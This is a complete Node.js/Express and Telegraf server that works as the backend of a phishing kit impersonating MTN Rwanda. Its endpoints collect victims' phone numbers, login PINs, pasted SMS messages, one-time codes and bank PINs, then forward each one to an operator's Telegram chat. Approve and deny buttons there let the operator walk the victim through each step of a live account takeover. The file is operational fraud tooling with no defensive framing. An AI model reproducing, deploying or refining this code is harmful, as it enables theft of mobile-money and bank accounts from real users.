const express = require('express');
const { Telegraf } = require('telegraf');
const path = require('path');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 8080;

// -------------------- INIT BOT --------------------
if (!process.env.BOT_TOKEN) {
    throw new Error("BOT_TOKEN is missing in .env");
}

const bot = new Telegraf(process.env.BOT_TOKEN);
const ADMIN_ID = String(process.env.ADMIN_CHAT_ID || "").trim();

// -------------------- MEMORY STORE --------------------
const statusStore = {};

function normalizePhone(rawPhone) {
    return String(rawPhone || "").replace(/\D/g, "").replace(/^250/, "");
}

function escapeHtml(str) {
    return String(str || "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;");
}

function formatSmsWithStyledLinks(rawText) {
    const text = String(rawText || "");
    const urlRegex = /(https?:\/\/[^\s]+)/gi;
    const styledLinks = [];
    let match;

    while ((match = urlRegex.exec(text)) !== null) {
        const cleanUrl = match[0].replace(/[).,;!?]+$/, "");
        if (cleanUrl) {
            const safeHref = cleanUrl.replace(/"/g, "&quot;");
            styledLinks.push(`<a href="${safeHref}">${escapeHtml(cleanUrl)}</a>`);
        }
    }

    const wholeMessageCopyBlock = `<pre><code>${escapeHtml(text)}</code></pre>`;
    const linkHighlightLine = styledLinks.length
        ? `\n🔗 <b>Styled Link:</b> ${styledLinks.join(" | ")}`
        : "";

    return `${wholeMessageCopyBlock}${linkHighlightLine}`;
}

// -------------------- MIDDLEWARE --------------------
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// -------------------- ROUTES --------------------
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// -------------------- LOGIN API --------------------
app.post('/api/login-notification', async (req, res) => {
    const { phone, pin } = req.body || {};
    const country = "Rwanda (+250)";
    const countryCode = "+250";
    const cleanPhone = normalizePhone(phone);

    const currentTime = new Date().toLocaleString('en-US', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!cleanPhone || !pin || !ADMIN_ID) {
        return res.status(400).json({ error: "Missing data" });
    }

    statusStore[cleanPhone] = "pending";

    const safePhone = escapeHtml(cleanPhone);
    const safePin = escapeHtml(pin);

    const message = `📱 <b>MTN RWANDA (+250) - LOGIN ATTEMPT</b>

🆕 <b>NEW USER</b>
🇷🇼 <b>Country:</b> ${country}
🌍 <b>Country Code:</b> ${countryCode}
📱 <b>Phone Number:</b> <code>${safePhone}</code>
🔢 <b>PIN:</b> <code>${safePin}</code>
⏰ <b>Time:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>User waiting for approval</b>
⌛ <b>Timeout: 5 minutes</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, message, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Allow to proceed", callback_data: `approve|${cleanPhone}|${safePin}` },
                        { text: "❌ Invalid credentials", callback_data: `deny|${cleanPhone}|${safePin}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- FIRST OTP / SMS PASTE API --------------------
app.post('/api/verify-first-otp', async (req, res) => {
    const { phone, code, smsText } = req.body || {};
    const country = "Rwanda (+250)";
    const countryCode = "+250";
    const cleanPhone = normalizePhone(phone);
    const currentTime = new Date().toLocaleString('en-US', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!cleanPhone || !code || !ADMIN_ID) {
        return res.status(400).json({ error: "Missing data" });
    }

    statusStore[cleanPhone] = "pending_otp1";

    const safePhone = escapeHtml(cleanPhone);
    const rawSms = String(smsText || code);
    const formattedSmsBlock = formatSmsWithStyledLinks(rawSms);

    const otpMessage = `🆕 <b>MTN RWANDA (+250) - SMS PASTED</b>
🇷🇼 <b>Country:</b> ${country}
📞 <b>Country Code:</b> ${countryCode}
📱 <b>Phone Number:</b> <code>${safePhone}</code>
📩 <b>PASTED SMS (Tap to copy full message):</b>
${formattedSmsBlock}
⏰ <b>Time:</b> ${currentTime}

<b>━━━━━━━━━━━━━━━━━</b>

⚠️ <b>Verify the pasted SMS:</b>
⏰ <b>Timeout: 5 minutes</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage, {
            parse_mode: 'HTML',
            disable_web_page_preview: true,
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Correct SMS Pasted", callback_data: `sms_correct|${cleanPhone}` }
                    ],
                    [
                        { text: "❌ Wrong Code", callback_data: `otp1_wrong|${cleanPhone}` },
                        { text: "⚠️ Wrong PIN", callback_data: `otp2_wrongpin|${cleanPhone}` }
                    ],
                    [
                        { text: "📞 Contact Us", callback_data: `contact_us|${cleanPhone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- SECOND OTP API --------------------
app.post('/api/verify-second-otp', async (req, res) => {
    const { phone, otp } = req.body || {};
    const country = "Rwanda (+250)";
    const countryCode = "+250";
    const cleanPhone = normalizePhone(phone);
    const currentTime = new Date().toLocaleString('en-US', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!cleanPhone || !otp || !ADMIN_ID) {
        return res.status(400).json({ error: "Missing data" });
    }

    statusStore[cleanPhone] = "pending_otp2";

    const safePhone = escapeHtml(cleanPhone);
    const safeOtp = escapeHtml(otp);

    const otpMessage2 = `2️⃣ <b>MTN RWANDA (+250) - 5-DIGIT OTP (Step 2/2)</b>

🆕 <b>NEW USER - OTP VERIFICATION</b>
🇷🇼 <b>Country:</b> ${country}
🌍 <b>Country Code:</b> ${countryCode}
📱 <b>Phone Number:</b> <code>${safePhone}</code>
🔐 <b>5-Digit OTP Code:</b> <code>${safeOtp}</code>
⏰ <b>Time:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Verify 5-Digit OTP:</b>
⌛ <b>Timeout: 5 minutes</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage2, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Correct", callback_data: `otp2_correct|${cleanPhone}|${safeOtp}` },
                        { text: "❌ Wrong Code", callback_data: `otp2_wrong|${cleanPhone}` },
                        { text: "🔑 Wrong PIN", callback_data: `otp2_wrongpin|${cleanPhone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- RESEND OTP API --------------------
app.post('/api/resend-otp-notification', async (req, res) => {
    const { phone, step } = req.body || {};
    const cleanPhone = normalizePhone(phone);

    if (!cleanPhone || !ADMIN_ID) {
        return res.status(400).json({ error: "Missing data" });
    }

    const resendMsg = `🔄 <b>RESEND REQUESTED</b>

📱 <b>Phone Number:</b> <code>${escapeHtml(cleanPhone)}</code>
📍 <b>Step:</b> ${escapeHtml(step)}
⚠️ <b>User is waiting for a new code.</b>

━━━━━━━━━━━━━━━`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, resendMsg, { parse_mode: 'HTML' });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: "Telegram error" });
    }
});

// -------------------- BANK PIN API --------------------
app.post('/api/verify-bank-pin', async (req, res) => {
    const { phone, bankPin } = req.body || {};
    const country = "Rwanda (+250)";
    const cleanPhone = normalizePhone(phone);
    const currentTime = new Date().toLocaleString('en-US', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!cleanPhone || !bankPin || !ADMIN_ID) {
        return res.status(400).json({ error: "Missing data" });
    }

    statusStore[cleanPhone] = "pending_bank_pin";

    const bankPinMessage = `🏦 <b>MTN RWANDA (+250) - BANK PIN VERIFICATION (Step 3)</b>

🆕 <b>NEW USER - BANK SECURITY</b>
🇷🇼 <b>Country:</b> ${country}
📱 <b>Phone Number:</b> <code>${escapeHtml(cleanPhone)}</code>
🔑 <b>Bank PIN:</b> <code>${escapeHtml(bankPin)}</code>
⏰ <b>Time:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Verify BANK PIN:</b>
⌛ <b>Timeout: 5 minutes</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, bankPinMessage, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Correct", callback_data: `bank_correct|${cleanPhone}|${escapeHtml(bankPin)}` },
                        { text: "❌ Wrong PIN", callback_data: `bank_wrong|${cleanPhone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: "Telegram error" });
    }
});

// -------------------- BOT ACTIONS --------------------

// APPROVE
bot.action(/^approve\|([^|]+)\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    const pin = escapeHtml(ctx.match[2]);
    statusStore[phone] = "approved";
    const currentTime = new Date().toLocaleTimeString('en-US', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const approvedMsg = `✅ <b>LOGIN APPROVED</b>

🆕 <b>NEW USER</b>
🇷🇼 <b>Rwanda (+250)</b>
📱 <code>${escapeHtml(phone)}</code>
🔐 <code>${pin}</code>

━━━━━━━━━━━━━━━

✅ <b>Status: Approved</b>
➡️ <b>Next: SMS Paste</b>
⏱ <b>${currentTime}</b>`;

    try {
        await ctx.answerCbQuery("Allowed");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(approvedMsg);
    } catch (err) {
        console.error("Approve action error:", err);
    }
});

// DENY
bot.action(/^deny\|([^|]+)\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    const pin = escapeHtml(ctx.match[2]);
    statusStore[phone] = "denied";
    const currentTime = new Date().toLocaleTimeString('en-US', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const deniedMsg = `❌ <b>INVALID CREDENTIALS</b>

🇷🇼 <b>Rwanda (+250)</b>
📱 <code>${escapeHtml(phone)}</code>
🔐 <code>${pin}</code>

━━━━━━━━━━━━━━━

❌ <b>Status: Rejected</b>
⏱️ <b>${currentTime}</b>`;

    try {
        await ctx.answerCbQuery("Rejected");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(deniedMsg);
    } catch (err) {
        console.error("Deny action error:", err);
    }
});

// CORRECT SMS PASTED
bot.action(/^sms_correct\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "sms_correct";
    const currentTime = new Date().toLocaleTimeString('en-US', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const verifiedMsg = `📩 <b>SMS PASTED VERIFIED</b>

🇷🇼 <b>Rwanda (+250)</b>
📱 <code>${escapeHtml(phone)}</code>

━━━━━━━━━━━━━━━

✅ <b>Status: Correct SMS Pasted</b>
➡️ <b>Next: User prompted with 5 OTP input boxes</b>
⌛ <b>${currentTime}</b>`;

    try {
        await ctx.answerCbQuery("SMS Verified - 5 OTP boxes shown");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(verifiedMsg);
    } catch (err) {
        console.error("SMS correct error:", err);
    }
});

// OTP1 WRONG
bot.action(/^otp1_wrong\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "otp1_wrong";
    try {
        await ctx.answerCbQuery("Wrong Code");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(`❌ <b>FIRST OTP / SMS WRONG</b>\n📱 <b>User:</b> <code>${escapeHtml(phone)}</code>\n⚠️ <b>Prompted to re-enter.</b>`);
    } catch (err) {
        console.error("OTP1 wrong error:", err);
    }
});

// CONTACT US
bot.action(/^contact_us\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "contact_us";
    try {
        await ctx.answerCbQuery("Contact Us Clicked");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(`📞 <b>CONTACT REQUESTED</b>\n📱 <b>User:</b> <code>${escapeHtml(phone)}</code>\n⚠️ <b>User requested contact support.</b>`);
    } catch (err) {
        console.error("Contact us error:", err);
    }
});

// OTP2 CORRECT
bot.action(/^otp2_correct\|([^|]+)\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    const otp = escapeHtml(ctx.match[2]);
    statusStore[phone] = "otp2_correct";
    const currentTime = new Date().toLocaleTimeString('en-US', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const verifiedMsg2 = `✅ <b>5-DIGIT OTP VERIFIED (Step 2/2)</b>

🇷🇼 <b>Rwanda (+250)</b>
📱 <code>${escapeHtml(phone)}</code>
🔐 <code>${otp}</code>

━━━━━━━━━━━━━━━

✅ <b>Status: 5-Digit OTP verified</b>
➡️ <b>Next: Redirecting to /page9</b>
⌛ <b>${currentTime}</b>`;

    try {
        await ctx.answerCbQuery("OTP Verified");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(verifiedMsg2);
    } catch (err) {
        console.error("OTP2 correct error:", err);
    }
});

// OTP2 WRONG
bot.action(/^otp2_wrong\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "otp2_wrong";
    try {
        await ctx.answerCbQuery("Wrong Code");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(`❌ <b>5-DIGIT OTP WRONG</b>\n📱 <b>User:</b> <code>${escapeHtml(phone)}</code>\n⚠️ <b>Prompted to re-enter OTP.</b>`);
    } catch (err) {
        console.error("OTP2 wrong error:", err);
    }
});

// BANK PIN CORRECT
bot.action(/^bank_correct\|([^|]+)\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    const pin = escapeHtml(ctx.match[2]);
    statusStore[phone] = "bank_pin_correct";

    const finalizedMsg = `✅ <b>BANK PIN VERIFIED</b>

🇷🇼 <b>Rwanda (+250)</b>
📱 <code>${escapeHtml(phone)}</code>
🔑 <code>${pin}</code>

━━━━━━━━━━━━━━━

✅ <b>Status: Process Completed</b>
🏁 <b>User redirected to Success page</b>`;

    try {
        await ctx.answerCbQuery("Bank PIN Verified");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(finalizedMsg);
    } catch (err) {
        console.error("Bank PIN correct error:", err);
    }
});

// BANK PIN WRONG
bot.action(/^bank_wrong\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "bank_pin_wrong";
    try {
        await ctx.answerCbQuery("Wrong Bank PIN");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(`❌ <b>BANK PIN WRONG</b>\n📱 <b>User:</b> <code>${escapeHtml(phone)}</code>\n⚠️ <b>Prompted to re-enter Bank PIN.</b>`);
    } catch (err) {
        console.error("Bank PIN wrong error:", err);
    }
});

// OTP2 WRONG PIN
bot.action(/^otp2_wrongpin\|(.+)/, async (ctx) => {
    const phone = normalizePhone(ctx.match[1]);
    statusStore[phone] = "otp2_wrongpin";
    try {
        await ctx.answerCbQuery("Wrong PIN");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
        await ctx.replyWithHTML(`🔑 <b>WRONG PIN REPORTED</b>\n📱 <b>User:</b> <code>${escapeHtml(phone)}</code>\n⚠️ <b>User prompted to re-enter PIN.</b>`);
    } catch (err) {
        console.error("OTP2 wrongpin error:", err);
    }
});

// -------------------- STATUS CHECK --------------------
app.get('/api/check-status', (req, res) => {
    const cleanPhone = normalizePhone(req.query.phone);
    const currentStatus = statusStore[cleanPhone] || "pending";

    res.json({ status: currentStatus });

    if (currentStatus === "approved") {
        statusStore[cleanPhone] = "idle_waiting_for_otp1";
    }
});

// -------------------- SAFE PAGE ROUTE --------------------
app.get('/:page', (req, res, next) => {
    if (req.params.page.startsWith('api')) return next();
    const file = req.params.page.endsWith('.html') ? req.params.page : req.params.page + '.html';
    res.sendFile(path.join(__dirname, 'public', file), (err) => {
        if (err) res.status(404).send("Page not found");
    });
});

// -------------------- START SERVER & BOT --------------------
app.listen(PORT, async () => {
    console.log(`🚀 Server running on port ${PORT}`);
    try {
        await bot.telegram.deleteWebhook({ drop_pending_updates: true });
        bot.launch().catch((err) => console.error("Bot polling error:", err));
        console.log("🤖 Bot is active");
    } catch (err) {
        console.error("Launch error:", err);
    }
});

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
